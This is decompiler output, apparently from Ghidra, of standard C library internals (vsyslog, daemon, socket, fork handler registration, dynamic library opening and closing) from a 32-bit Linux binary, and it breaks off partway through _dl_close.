/* WARNING: Instruction at (ram,0x080bb090) overlaps instruction at (ram,0x080bb08f)
    */

void vsyslog(int __pri,char *__fmt,__gnuc_va_list __ap)

{
  undefined4 uVar1;
  FILE *__stream;
  tm *__tp;
  FILE *__stream_00;
  char *pcVar2;
  ssize_t sVar3;
  __pid_t _Var4;
  int iVar5;
  int in_GS_OFFSET;
  int local_84;
  tm local_80;
  char local_51 [4];
  char acStack_4d [4];
  char acStack_49 [4];
  char acStack_45 [3];
  char local_42 [14];
  iovec local_34;
  undefined4 local_2c;
  undefined4 local_28;
  char *local_24;
  undefined4 local_20;
  undefined1 *local_1c;
  char *local_18;
  time_t local_14;
  
  local_18 = (char *)0x0;
  local_1c = (undefined1 *)0x0;
  uVar1 = *(undefined4 *)(in_GS_OFFSET + -0x18);
  if ((__pri & 0xfffffc00U) != 0) {
    syslog(0x23,"syslog: unknown facility/priority: %x",__pri);
    __pri = __pri & 0x3ff;
  }
  if ((LogMask >> ((byte)__pri & 7) & 1U) == 0) {
    return;
  }
  if ((__pri & 0x3f8U) == 0) {
    __pri = __pri | LogFacility;
    __stream = open_memstream(&local_18,(size_t *)&local_1c);
    if (__stream == (FILE *)0x0) goto LAB_080bb0d7;
LAB_080baf03:
    __fsetlocking(__stream,2);
    fprintf(__stream,"<%d>",__pri);
    time(&local_14);
    __tp = localtime_r(&local_14,&local_80);
    pcVar2 = __stream->_IO_write_ptr;
    __stream_00 = (FILE *)strftime_l(pcVar2,(int)__stream->_IO_write_end - (int)pcVar2,"%h %e %T ",
                                     __tp,(__locale_t)_nl_C_locobj);
    __stream->_IO_write_ptr = pcVar2 + (int)__stream_00;
    local_84 = ftell(__stream_00);
    if ((LogTag != (char *)0x0) ||
       (LogTag = program_invocation_short_name, program_invocation_short_name != (undefined *)0x0))
    {
      fputs_unlocked(LogTag,__stream);
    }
    if (((byte)LogStat & 1) != 0) {
      _Var4 = getpid();
      fprintf(__stream,"[%d]",_Var4);
    }
    if (LogTag != (char *)0x0) {
      pcVar2 = __stream->_IO_write_ptr;
      if (pcVar2 < __stream->_IO_write_end) {
        *pcVar2 = ':';
        pcVar2 = pcVar2 + 1;
        __stream->_IO_write_ptr = pcVar2;
      }
      else {
        __overflow(__stream,0x3a);
        pcVar2 = __stream->_IO_write_ptr;
      }
      if (pcVar2 < __stream->_IO_write_end) {
        *pcVar2 = ' ';
        __stream->_IO_write_ptr = pcVar2 + 1;
      }
      else {
        __overflow(__stream,0x20);
      }
    }
    *(undefined4 *)(in_GS_OFFSET + -0x18) = uVar1;
    vfprintf(__stream,__fmt,__ap);
    fclose(__stream);
  }
  else {
    __stream = open_memstream(&local_18,(size_t *)&local_1c);
    if (__stream != (FILE *)0x0) goto LAB_080baf03;
LAB_080bb0d7:
    local_51[0] = s_out_of_memory___08109bb5[0];
    local_51[1] = s_out_of_memory___08109bb5[1];
    local_51[2] = s_out_of_memory___08109bb5[2];
    local_51[3] = s_out_of_memory___08109bb5[3];
    acStack_4d[0] = s_out_of_memory___08109bb5[4];
    acStack_4d[1] = s_out_of_memory___08109bb5[5];
    acStack_4d[2] = s_out_of_memory___08109bb5[6];
    acStack_4d[3] = s_out_of_memory___08109bb5[7];
    acStack_49[0] = s_out_of_memory___08109bb5[8];
    acStack_49[1] = s_out_of_memory___08109bb5[9];
    acStack_49[2] = s_out_of_memory___08109bb5[10];
    acStack_49[3] = s_out_of_memory___08109bb5[0xb];
    acStack_45[0] = s_out_of_memory___08109bb5[0xc];
    acStack_45[1] = s_out_of_memory___08109bb5[0xd];
    acStack_45[2] = s_out_of_memory___08109bb5[0xe];
    local_42[0] = s_out_of_memory___08109bb5[0xf];
    iVar5 = getpid();
    pcVar2 = (char *)&local_28;
    do {
      pcVar2 = pcVar2 + -1;
      *pcVar2 = (char)(iVar5 % 10) + '0';
      iVar5 = iVar5 / 10;
    } while (iVar5 != 0);
    local_1c = (undefined1 *)mempcpy(acStack_45 + 3,pcVar2,(int)&local_28 - (int)pcVar2);
    *local_1c = 0x5d;
    local_1c[1] = 0;
    local_18 = local_51;
    local_1c = local_1c + (1 - (int)local_18);
    local_84 = 0;
  }
  if (((byte)LogStat & 0x20) != 0) {
    local_34.iov_base = local_18 + local_84;
    local_34.iov_len = (int)local_1c - local_84;
    if (local_18[(int)(local_1c + -1)] == '\n') {
      iVar5 = 0;
    }
    else {
      local_2c = &DAT_08116b3a;
      local_28 = 1;
      iVar5 = 8;
    }
                    /* try { // try from 080bb020 to 080bb024 has its CatchHandler @ 080bb323 */
    writev(2,&local_34,(iVar5 >> 3) + 1);
  }
  iVar5 = syslog_lock;
  local_24 = local_18;
  local_20 = 0;
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    if (syslog_lock == 0) {
      syslog_lock = 1;
    }
  }
  else {
    LOCK();
    if (syslog_lock == 0) {
      syslog_lock = 1;
    }
    UNLOCK();
  }
  if (iVar5 != 0) {
    __lll_mutex_lock_wait();
  }
  if (connected == 0) {
                    /* try { // try from 080bb160 to 080bb226 has its CatchHandler @ 080bb331 */
    openlog_internal();
  }
  if (LogType == 1) {
    local_1c = local_1c + 1;
  }
  if (connected != 0) {
    sVar3 = send(LogFile,local_18,(size_t)local_1c,0x4000);
    if (-1 < sVar3) goto LAB_080bb084;
    if (connected != 0) {
      close(LogFile);
      LogFile = -1;
      connected = 0;
      openlog_internal();
      if (connected != 0) {
        sVar3 = send(LogFile,local_18,(size_t)local_1c,0x4000);
        if (-1 < sVar3) goto LAB_080bb084;
        if (connected != 0) {
          close(LogFile);
          LogFile = -1;
          connected = 0;
        }
      }
    }
  }
                    /* try { // try from 080bb2bc to 080bb2ea has its CatchHandler @ 080bb331 */
  if ((((byte)LogStat & 2) != 0) && (iVar5 = open("/dev/console",0x101,0), -1 < iVar5)) {
    dprintf(iVar5,"%s\r\n",local_18 + local_84);
    close(iVar5);
  }
LAB_080bb084:
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    syslog_lock = syslog_lock + -1;
  }
  LOCK();
  syslog_lock = syslog_lock + -1;
  UNLOCK();
  if (syslog_lock != 0) {
    __lll_mutex_unlock_wake();
  }
  if (local_51 != local_18) {
    free(local_18);
  }
  return;
}

// ---- _L_mutex_lock_597 @ 080bb38f ----

/* WARNING: Instruction at (ram,0x080bb090) overlaps instruction at (ram,0x080bb08f)
    */

void * _L_mutex_lock_597(void)

{
  void *__ptr;
  void *pvVar1;
  ssize_t sVar2;
  int iVar3;
  int unaff_EBP;
  int in_GS_OFFSET;
  
  __lll_mutex_lock_wait();
  iVar3 = connected;
  if (connected == 0) {
    openlog_internal();
    iVar3 = connected;
  }
  connected = iVar3;
  if (LogType == 1) {
    *(int *)(unaff_EBP + -0x18) = *(int *)(unaff_EBP + -0x18) + 1;
  }
  if (iVar3 != 0) {
    sVar2 = send(LogFile,*(void **)(unaff_EBP + -0x14),*(size_t *)(unaff_EBP + -0x18),0x4000);
    if (-1 < sVar2) goto LAB_080bb084;
    if (connected != 0) {
      close(LogFile);
      LogFile = -1;
      connected = 0;
      openlog_internal();
      if (connected != 0) {
        sVar2 = send(LogFile,*(void **)(unaff_EBP + -0x14),*(size_t *)(unaff_EBP + -0x18),0x4000);
        if (-1 < sVar2) goto LAB_080bb084;
        if (connected != 0) {
          close(LogFile);
          LogFile = -1;
          connected = 0;
        }
      }
    }
  }
  if ((((byte)LogStat & 2) != 0) && (iVar3 = open("/dev/console",0x101,0), -1 < iVar3)) {
    *(int *)(unaff_EBP + -0x80) = *(int *)(unaff_EBP + -0x80) + *(int *)(unaff_EBP + -0x14);
    dprintf(iVar3,"%s\r\n",*(undefined4 *)(unaff_EBP + -0x80));
    close(iVar3);
  }
LAB_080bb084:
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    syslog_lock = syslog_lock + -1;
  }
  LOCK();
  syslog_lock = syslog_lock + -1;
  UNLOCK();
  if (syslog_lock != 0) {
    __lll_mutex_unlock_wake();
  }
  __ptr = *(void **)(unaff_EBP + -0x14);
  pvVar1 = (void *)(unaff_EBP + -0x4d);
  if (pvVar1 != __ptr) {
    pvVar1 = __ptr;
    free(__ptr);
  }
  return pvVar1;
}

// ---- daemon @ 080bb3b0 ----

int daemon(int __nochdir,int __noclose)

{
  code *pcVar1;
  __pid_t _Var2;
  int __fildes;
  int iVar3;
  int in_GS_OFFSET;
  stat64 local_68;
  
  _Var2 = fork();
  if (_Var2 != -1) {
    if (_Var2 != 0) {
      _exit(0);
    }
    _Var2 = setsid();
    if (_Var2 != -1) {
      if (__nochdir == 0) {
        chdir("/");
      }
      if (__noclose != 0) {
        return 0;
      }
      __fildes = __open_nocancel("/dev/null",2,0);
      if ((__fildes == -1) || (iVar3 = __fxstat64(3,__fildes,&local_68), iVar3 != 0)) {
        pcVar1 = (code *)swi(0x80);
        (*pcVar1)();
        return -1;
      }
      if (((local_68.st_mode & 0xf000) == 0x2000) &&
         ((int)local_68.st_rdev == 0x103 && local_68.st_rdev._4_4_ == 0)) {
        dup2(__fildes,0);
        dup2(__fildes,1);
        dup2(__fildes,2);
        if (__fildes < 3) {
          return 0;
        }
        close(__fildes);
        return 0;
      }
      pcVar1 = (code *)swi(0x80);
      (*pcVar1)();
      *(undefined4 *)(in_GS_OFFSET + -0x18) = 0x13;
      return -1;
    }
  }
  return -1;
}

// ---- get_proc_path @ 080bb5b4 ----

char * __regparm3 get_proc_path(undefined4 param_1,undefined4 param_2)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  char *pcVar5;
  bool bVar6;
  undefined1 local_28 [4];
  char *local_24;
  char *local_20;
  
  iVar2 = setmntent("/etc/mtab","r",param_2,param_1);
  if ((iVar2 != 0) || (iVar2 = setmntent("/etc/fstab","r"), iVar2 != 0)) {
    __fsetlocking(iVar2,2);
    do {
      iVar3 = getmntent_r(iVar2,local_28,param_1,param_2);
      bVar6 = iVar3 == 0;
      if (bVar6) {
        endmntent(iVar2);
        goto LAB_080bb660;
      }
      iVar3 = 5;
      pcVar4 = local_20;
      pcVar5 = "proc";
      do {
        if (iVar3 == 0) break;
        iVar3 = iVar3 + -1;
        bVar6 = *pcVar4 == *pcVar5;
        pcVar4 = pcVar4 + 1;
        pcVar5 = pcVar5 + 1;
      } while (bVar6);
    } while (!bVar6);
    endmntent(iVar2);
    if (local_24 != (char *)0x0) {
      pcVar4 = strdup(local_24);
      if (pcVar4 != (char *)0x0) {
        pcVar5 = (char *)0x0;
        LOCK();
        pcVar1 = pcVar4;
        if (mount_proc != (char *)0x0) {
          pcVar5 = mount_proc;
          pcVar1 = mount_proc;
        }
        mount_proc = pcVar1;
        UNLOCK();
        if (pcVar5 != (char *)0x0) {
          free(pcVar4);
        }
        return mount_proc;
      }
      return local_24;
    }
  }
LAB_080bb660:
  return "/proc";
}

// ---- socket @ 080bbbf0 ----

int socket(int __domain,int __type,int __protocol)

{
  code *pcVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  pcVar1 = (code *)swi(0x80);
  uVar2 = (*pcVar1)();
  if (uVar2 < 0xffffff83) {
    return uVar2;
  }
  *(uint *)(in_GS_OFFSET + -0x18) = -uVar2;
  return -1;
}

// ---- __register_atfork @ 080bbcc4 ----

/* WARNING: Instruction at (ram,0x080bbd52) overlaps instruction at (ram,0x080bbd51)
    */

byte __register_atfork(int param_1,int param_2,int param_3,int param_4)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  int *piVar4;
  int extraout_EDX;
  int in_GS_OFFSET;
  
  iVar1 = __fork_lock;
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    if (__fork_lock == 0) {
      __fork_lock = 1;
    }
  }
  else {
    LOCK();
    if (__fork_lock == 0) {
      __fork_lock = 1;
    }
    UNLOCK();
  }
  if (iVar1 != 0) {
    __lll_mutex_lock_wait();
  }
  puVar2 = &fork_handler_pool;
  do {
    iVar1 = 0;
    puVar3 = puVar2;
    do {
      if (puVar3[6] == 0) {
        iVar1 = iVar1 * 0x1c;
        goto LAB_080bbd0f;
      }
      iVar1 = iVar1 + 1;
      puVar3 = puVar3 + 7;
    } while (iVar1 != 0x30);
    puVar2 = (undefined4 *)*puVar2;
  } while (puVar2 != (undefined4 *)0x0);
  puVar2 = (undefined4 *)calloc(1,0x544);
  if (puVar2 == (undefined4 *)0x0) {
    piVar4 = (int *)0x0;
  }
  else {
    *puVar2 = fork_handler_pool;
    iVar1 = 0x524;
    fork_handler_pool = puVar2;
LAB_080bbd0f:
    piVar4 = (int *)((int)puVar2 + iVar1 + 4);
    piVar4[5] = 1;
    piVar4[6] = 0;
    piVar4[1] = param_1;
    piVar4[2] = param_2;
    piVar4[3] = param_3;
    piVar4[4] = param_4;
    *piVar4 = (int)__fork_handlers;
    __fork_handlers = piVar4;
  }
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    __fork_lock = __fork_lock + -1;
  }
  LOCK();
  __fork_lock = __fork_lock + -1;
  UNLOCK();
  if (__fork_lock != 0) {
    __lll_mutex_unlock_wake();
    piVar4 = (int *)extraout_EDX;
  }
  return -(piVar4 == (int *)0x0) & 0xc;
}

// ---- dl_open_worker @ 080bd5c0 ----

void dl_open_worker(undefined4 *param_1)

{
  char cVar1;
  byte bVar2;
  char *pcVar3;
  int iVar4;
  int iVar5;
  char *pcVar6;
  void *pvVar7;
  undefined4 *puVar8;
  int *piVar9;
  uint uVar10;
  int iVar11;
  int *piVar12;
  uint uVar13;
  undefined4 *puVar14;
  undefined4 uVar15;
  undefined4 *puVar16;
  undefined *puStackY_60;
  int aiStack_54 [2];
  int local_4c;
  uint local_48;
  char acStack_40 [12];
  char *local_34;
  uint local_30;
  char local_29;
  int local_28;
  int local_24;
  int local_20;
  uint local_1c;
  int local_18;
  uint local_14;
  
  local_34 = (char *)*param_1;
  local_30 = param_1[1];
  puStackY_60 = (undefined *)0x80bd5e2;
  pcVar3 = strchr(local_34,0x24);
  if (pcVar3 == (char *)0x0) {
    iVar4 = param_1[5];
    if (iVar4 != -2) {
      puStackY_60 = (undefined *)0x80bd90a;
      pcVar6 = strchr(local_34,0x2f);
      piVar12 = &local_4c;
      if (pcVar6 != (char *)0x0) {
        local_28 = 0;
        pcVar6 = local_34;
        goto LAB_080bd63b;
      }
    }
  }
  else {
    iVar4 = param_1[5];
  }
  piVar12 = &local_4c;
  local_28 = _dl_ns;
  for (iVar5 = _dl_ns;
      (iVar11 = local_28, iVar5 != 0 &&
      (((uint)param_1[2] < *(uint *)(iVar5 + 0x19c) ||
       (iVar11 = iVar5, *(uint *)(iVar5 + 0x1a0) <= (uint)param_1[2]))));
      iVar5 = *(int *)(iVar5 + 0xc)) {
  }
  local_28 = iVar11;
  if (iVar4 == -2) {
    if (local_28 == 0) {
      param_1[5] = 0;
    }
    else {
      param_1[5] = *(undefined4 *)(local_28 + 0x18);
    }
  }
  pcVar6 = local_34;
  if (pcVar3 == (char *)0x0) goto LAB_080bd63b;
  uVar13 = 0xffffffff;
  pcVar3 = local_34;
  do {
    if (uVar13 == 0) break;
    uVar13 = uVar13 - 1;
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  local_24 = ~uVar13 - 1;
  if (__libc_enable_secure != 0) {
    puStackY_60 = &UNK_080bdbd1;
    _dl_signal_error();
  }
  puStackY_60 = (undefined *)0x80bda0e;
  iVar5 = _dl_dst_count();
  iVar4 = local_24;
  if (iVar5 != 0) {
    pcVar3 = *(char **)(local_28 + 0x198);
    if (pcVar3 == (char *)0x0) {
      aiStack_54[1] = 0x80bdb4d;
      pcVar3 = (char *)_dl_get_origin();
      *(char **)(local_28 + 0x198) = pcVar3;
      if ((char *)0xfffffffd < pcVar3 + -1) goto LAB_080bdb41;
      uVar13 = 0xffffffff;
      do {
        if (uVar13 == 0) break;
        uVar13 = uVar13 - 1;
        cVar1 = *pcVar3;
        pcVar3 = pcVar3 + 1;
      } while (cVar1 != '\0');
      uVar13 = ~uVar13 - 1;
    }
    else if (pcVar3 == (char *)0xffffffff) {
LAB_080bdb41:
      uVar13 = 0;
    }
    else {
      uVar13 = 0xffffffff;
      do {
        if (uVar13 == 0) break;
        uVar13 = uVar13 - 1;
        cVar1 = *pcVar3;
        pcVar3 = pcVar3 + 1;
      } while (cVar1 != '\0');
      uVar13 = ~uVar13 - 1;
    }
    if (uVar13 < _dl_platformlen) {
      uVar13 = _dl_platformlen;
    }
    iVar4 = local_24 + iVar5 * (uVar13 - 7);
  }
  iVar4 = -(iVar4 + 0x1fU & 0xfffffff0);
  piVar12 = (int *)((int)&local_4c + iVar4);
  pcVar6 = acStack_40 + iVar4;
  *(undefined4 *)((int)aiStack_54 + iVar4 + 4) = 0;
  *(char **)((int)aiStack_54 + iVar4) = pcVar6;
  *(char **)(acStack_40 + iVar4 + -0x18) = local_34;
  *(int *)(acStack_40 + iVar4 + -0x1c) = local_28;
  *(undefined4 *)((int)&puStackY_60 + iVar4) = 0x80bda37;
  _dl_dst_substitute();
  if (*pcVar6 == '\0') {
    *(char **)(acStack_40 + iVar4 + -0x1c) = "empty dynamic string token substitution";
    *(undefined4 *)((int)&puStackY_60 + iVar4) = 0x80bdbbb;
    _dl_signal_error();
  }
LAB_080bd63b:
  local_34 = pcVar6;
  *(undefined4 *)((int)piVar12 + -4) = param_1[5];
  *(uint *)((int)piVar12 + -8) = local_30 | 0x10000000;
  *(undefined4 *)((int)piVar12 + -0xc) = 0;
  *(undefined4 *)((int)piVar12 + -0x10) = 2;
  *(undefined4 *)((int)piVar12 + -0x14) = 0x80bd658;
  iVar4 = _dl_map_object();
  param_1[4] = iVar4;
  if ((iVar4 != 0) && ((local_30 & 0x40000000) == 0)) {
    iVar5 = *(int *)(iVar4 + 0x178) + 1;
    *(int *)(iVar4 + 0x178) = iVar5;
    if (*(int *)(iVar4 + 0x158) == 0) {
      *(uint *)((int)piVar12 + -0x1c) = local_30 & 0x88000008;
      *(undefined4 *)((int)piVar12 + -0x20) = 0;
      *(undefined4 *)((int)piVar12 + -0x24) = 0x80bd6a9;
      _dl_map_object_deps();
      uVar13 = *(uint *)(iVar4 + 0x15c);
      if (uVar13 != 0) {
        uVar10 = 0;
        do {
          if (*(int *)(*(int *)(*(int *)(*(int *)(iVar4 + 0x158) + uVar10 * 4) + 0x14) + 0x184) == 0
             ) {
            *(undefined4 *)((int)piVar12 + -0x1c) = 0x80bd8c4;
            _dl_check_map_versions();
            uVar13 = *(uint *)(iVar4 + 0x15c);
          }
          uVar10 = uVar10 + 1;
        } while (uVar10 < uVar13);
      }
      *(undefined4 *)((int)piVar12 + -0x1c) = 0x80bd6e4;
      iVar5 = _dl_debug_initialize();
      *(undefined4 *)(iVar5 + 0xc) = 0;
      *(undefined4 *)((int)piVar12 + -0x1c) = 0x80bd6f0;
      _dl_debug_state();
      if (((local_30 & 3) == 1) && (_dl_lazy != 0)) {
        uVar15 = 1;
        iVar5 = iVar4;
      }
      else {
        uVar15 = 0;
        iVar5 = iVar4;
      }
      do {
        iVar11 = iVar5;
        iVar5 = *(int *)(iVar11 + 0xc);
      } while (*(int *)(iVar11 + 0xc) != 0);
      bVar2 = *(byte *)(*(int *)(iVar11 + 0x14) + 0x17c);
      while( true ) {
        if ((bVar2 & 4) == 0) {
          *(undefined4 *)((int)piVar12 + -0x1c) = 0;
          *(undefined4 *)((int)piVar12 + -0x20) = uVar15;
          *(undefined4 *)((int)piVar12 + -0x24) = *(undefined4 *)(iVar11 + 0x1bc);
          *(int *)((int)piVar12 + -0x28) = iVar11;
          *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bd73e;
          _dl_relocate_object();
        }
        if (iVar4 == iVar11) break;
        iVar11 = *(int *)(iVar11 + 0x10);
        bVar2 = *(byte *)(*(int *)(iVar11 + 0x14) + 0x17c);
      }
      local_48 = *(uint *)(iVar11 + 0x15c);
      if (*(uint *)(iVar11 + 0x15c) != 0) {
        local_14 = 0;
        local_29 = '\0';
        do {
          local_4c = *(int *)(*(int *)(iVar11 + 0x158) + local_14 * 4);
          if ((*(byte *)(local_4c + 0x17c) & 0xb) == 10) {
            piVar9 = *(int **)(local_4c + 0x1bc);
            if (*piVar9 == 0) {
              uVar13 = 0;
              local_1c = 1;
            }
            else {
              uVar13 = 0;
              do {
                uVar10 = uVar13;
                uVar13 = uVar10 + 1;
              } while (piVar9[uVar13] != 0);
              local_1c = uVar10 + 2;
            }
            uVar10 = *(uint *)(local_4c + 0x1b8);
            if (local_1c < uVar10) {
              local_18 = uVar13 << 2;
            }
            else {
              local_20 = uVar10 * 2;
              if (piVar9 == (int *)(local_4c + 0x1a8)) {
                *(uint *)((int)piVar12 + -0x28) = uVar10 * 8;
                *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bdb12;
                puVar8 = (undefined4 *)malloc(*(size_t *)((int)piVar12 + -0x28));
                if (puVar8 == (undefined4 *)0x0) goto LAB_080bdb8f;
                local_18 = uVar13 << 2;
                puVar14 = *(undefined4 **)(local_4c + 0x1bc);
                puVar16 = puVar8;
                for (uVar13 = uVar13 & 0x3fffffff; uVar13 != 0; uVar13 = uVar13 - 1) {
                  *puVar16 = *puVar14;
                  puVar14 = puVar14 + 1;
                  puVar16 = puVar16 + 1;
                }
                *(undefined4 **)(local_4c + 0x1bc) = puVar8;
              }
              else {
                *(uint *)((int)piVar12 + -0x24) = uVar10 * 8;
                *(int **)((int)piVar12 + -0x28) = piVar9;
                *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bd9a6;
                pvVar7 = realloc(*(void **)((int)piVar12 + -0x28),*(size_t *)((int)piVar12 + -0x24))
                ;
                if (pvVar7 == (void *)0x0) {
LAB_080bdb8f:
                  *(char **)((int)piVar12 + -0x28) = "cannot create scope list";
                  *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bdba5;
                  _dl_signal_error();
                }
                *(void **)(local_4c + 0x1bc) = pvVar7;
                local_18 = uVar13 << 2;
              }
              *(int *)(local_4c + 0x1b8) = local_20;
              piVar9 = *(int **)(local_4c + 0x1bc);
              local_48 = *(uint *)(iVar11 + 0x15c);
            }
            *(int *)((int)piVar9 + local_18) = iVar11 + 0x158;
            piVar9[local_1c] = 0;
          }
          else if (((*(byte *)(local_4c + 0x17c) & 8) == 0) && (*(int *)(local_4c + 0x220) != 0)) {
            *(int *)((int)piVar12 + -0x28) = local_4c;
            *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bd80f;
            _dl_add_to_slotinfo();
            if ((*(byte *)(local_4c + 0x17d) & 4) == 0) {
              local_29 = '\x01';
              local_48 = *(uint *)(iVar11 + 0x15c);
            }
            else {
              *(byte *)(local_4c + 0x17d) = *(byte *)(local_4c + 0x17d) & 0xfb;
              *(int *)((int)piVar12 + -0x28) = local_4c;
              *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bdaeb;
              (*(code *)_dl_init_static_tls)();
              local_29 = '\x01';
              local_48 = *(uint *)(iVar11 + 0x15c);
            }
          }
          local_14 = local_14 + 1;
        } while (local_14 < local_48);
        if ((local_29 != '\0') &&
           (_dl_tls_generation = _dl_tls_generation + 1, _dl_tls_generation == 0)) {
          *(char **)((int)piVar12 + -0x24) = "TLS generation counter wrapped!  Please report this.";
          *(undefined4 *)((int)piVar12 + -0x28) = 2;
          *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bd96b;
          _dl_dprintf();
          *(undefined4 *)((int)piVar12 + -0x28) = 0x7f;
          *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bd977;
          _exit(*(int *)((int)piVar12 + -0x28));
        }
      }
      *(undefined4 *)((int)piVar12 + -0x28) = param_1[8];
      *(undefined4 *)((int)piVar12 + -0x2c) = 0x80bd7c1;
      _dl_init();
      if ((local_30 & 0x100) != 0) {
        *(undefined4 *)((int)piVar12 + -0x20) = 0x80bd83f;
        iVar4 = add_to_global();
        if (iVar4 != 0) {
          return;
        }
      }
      if ((local_30 & 0x1000) != 0) {
        *(uint *)(iVar11 + 500) = *(uint *)(iVar11 + 500) | 8;
      }
      __libc_multiple_libcs = 1;
      if (((byte)_dl_debug_mask & 0x40) != 0) {
        *(undefined4 *)((int)piVar12 + -0x20) = *(undefined4 *)(iVar11 + 0x178);
        *(undefined4 *)((int)piVar12 + -0x24) = *(undefined4 *)(iVar11 + 0x18);
        *(undefined4 *)((int)piVar12 + -0x28) = *(undefined4 *)(iVar11 + 4);
        *(char **)((int)piVar12 + -0x2c) = "opening file=%s [%lu]; direct_opencount=%u\n\n";
        *(undefined4 *)((int)piVar12 + -0x30) = 0x80bd954;
        _dl_debug_printf();
      }
    }
    else {
      if (((byte)_dl_debug_mask & 0x40) != 0) {
        *(int *)((int)piVar12 + -0x14) = iVar5;
        *(undefined4 *)((int)piVar12 + -0x18) = *(undefined4 *)(iVar4 + 0x18);
        *(undefined4 *)((int)piVar12 + -0x1c) = *(undefined4 *)(iVar4 + 4);
        *(char **)((int)piVar12 + -0x20) = "opening file=%s [%lu]; direct_opencount=%u\n\n";
        *(undefined4 *)((int)piVar12 + -0x24) = 0x80bdb87;
        _dl_debug_printf();
      }
      if (((local_30 & 0x100) != 0) && ((*(byte *)(iVar4 + 0x17c) & 0x10) == 0)) {
        *(undefined4 *)((int)piVar12 + -0x14) = 0x80bda7b;
        add_to_global();
      }
    }
  }
  return;
}

// ---- _dl_close @ 080be5c0 ----

void _dl_close(int *param_1)

{
  uint *puVar1;
  code *pcVar2;
  int iVar3;
  char cVar4;
  uint uVar5;
  int *piVar6;
  uint uVar7;
  int *piVar8;
  int iVar9;
  undefined4 extraout_ECX;
  int *piVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  uint *puVar14;
  undefined1 *puVar15;
  undefined4 uVar16;
  uint uVar17;
  char *pcVar18;
  undefined1 auStack_7c [12];
  int *local_70;
  uint local_6c;
  int local_68;
  int *local_64;
  uint local_60;
  char *local_5c;
  int *local_58;
  uint *local_54;
  undefined1 *local_50;
  int local_4c;
  uint local_48;
  char local_41;
  uint local_40;
  uint local_3c;
  int local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  int local_28;
  int local_24;
  int *local_20;
  int *local_1c;
  char *local_18;
  uint local_14;
  
  local_4c = param_1[6];
  if (((*(byte *)(param_1 + 0x7d) & 8) == 0) || ((*(byte *)(param_1 + 0x5f) & 8) == 0)) {
    if (param_1[0x5e] == 0) {
      _dl_signal_error("shared object not open");
    }
    pthread_mutex_lock((pthread_mutex_t *)&_dl_load_lock);
    iVar12 = param_1[0x5e] + -1;
    param_1[0x5e] = iVar12;
    if ((iVar12 == 0) && ((*(byte *)(param_1 + 0x5f) & 3) == 2)) {
      local_50 = auStack_7c;
      if (dl_close_state_8181 == 0) {
        do {
          puVar15 = local_50;
          dl_close_state_8181 = 1;
          local_40 = (&DAT_0813ade4)[local_4c * 0xb];
          local_50 = puVar15;
          uVar5 = local_40 + 0x1e & 0xfffffff0;
          local_5c = (char *)((uint)(puVar15 + (0xf - uVar5)) & 0xfffffff0);
          local_60 = (uint)(puVar15 + uVar5 * -2 + 0xf) & 0xfffffff0;
          iVar3 = -(local_40 * 4 + 0x1e & 0xfffffff0);
          piVar6 = (int *)((uint)(puVar15 + iVar3 + uVar5 * -2 + 0xf) & 0xfffffff0);
          local_64 = piVar6;
          iVar12 = (&_dl_ns)[local_4c * 0xb];
          if (iVar12 != 0) {
            iVar9 = 0;
            do {
              *(int *)(iVar12 + 0x1fc) = iVar9;
              *piVar6 = iVar12;
              iVar9 = iVar9 + 1;
              iVar12 = *(int *)(iVar12 + 0xc);
              piVar6 = piVar6 + 1;
            } while (iVar12 != 0);
          }
          *(int **)(puVar15 + iVar3 + uVar5 * -2 + -4) = param_1;
          *(uint *)(puVar15 + iVar3 + uVar5 * -2 + -8) = local_40;
          *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = 0;
          *(char **)(puVar15 + iVar3 + uVar5 * -2 + -0x10) = local_5c;
          *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x14) = 0x80be73d;
          memset(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x10),
                 *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0xc),
                 *(size_t *)(puVar15 + iVar3 + uVar5 * -2 + -8));
          *(uint *)(puVar15 + iVar3 + uVar5 * -2 + -8) = local_40;
          *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0xc) = 0;
          *(uint *)(puVar15 + iVar3 + uVar5 * -2 + -0x10) = local_60;
          *(undefined4 *)(puVar15 + iVar3 + uVar5 * -2 + -0x14) = 0x80be74d;
          memset(*(void **)(puVar15 + iVar3 + uVar5 * -2 + -0x10),
                 *(int *)(puVar15 + iVar3 + uVar5 * -2 + -0xc),
                 *(size_t *)(puVar15 + iVar3 + uVar5 * -2 + -8));
          uVar17 = 0xffffffff;
LAB_080be758:
          uVar17 = uVar17 + 1;
          if (uVar17 < local_40) {
            while( true ) {
              iVar12 = local_64[uVar17];
              if (*(char *)(local_60 + uVar17) != '\0') goto LAB_080be758;
              if (((((*(byte *)(iVar12 + 0x17c) & 3) != 2) || (*(int *)(iVar12 + 0x178) != 0)) ||
                  ((*(byte *)(iVar12 + 500) & 8) != 0)) || (local_5c[uVar17] != '\0')) break;
              uVar17 = uVar17 + 1;
              if (local_40 <= uVar17) goto LAB_080be887;
            }
            *(undefined1 *)(local_60 + uVar17) = 1;
            local_5c[uVar17] = '\x01';
            *(undefined4 *)(iVar12 + 0x1fc) = 0xffffffff;
            piVar6 = *(int **)(iVar12 + 0x1e0);
            if (piVar6 != (int *)0x0) {
              iVar9 = piVar6[1];
              while (iVar9 != 0) {
                iVar9 = *(int *)(iVar9 + 0x1fc);
                if ((iVar9 != -1) && (local_5c[iVar9] == '\0')) {
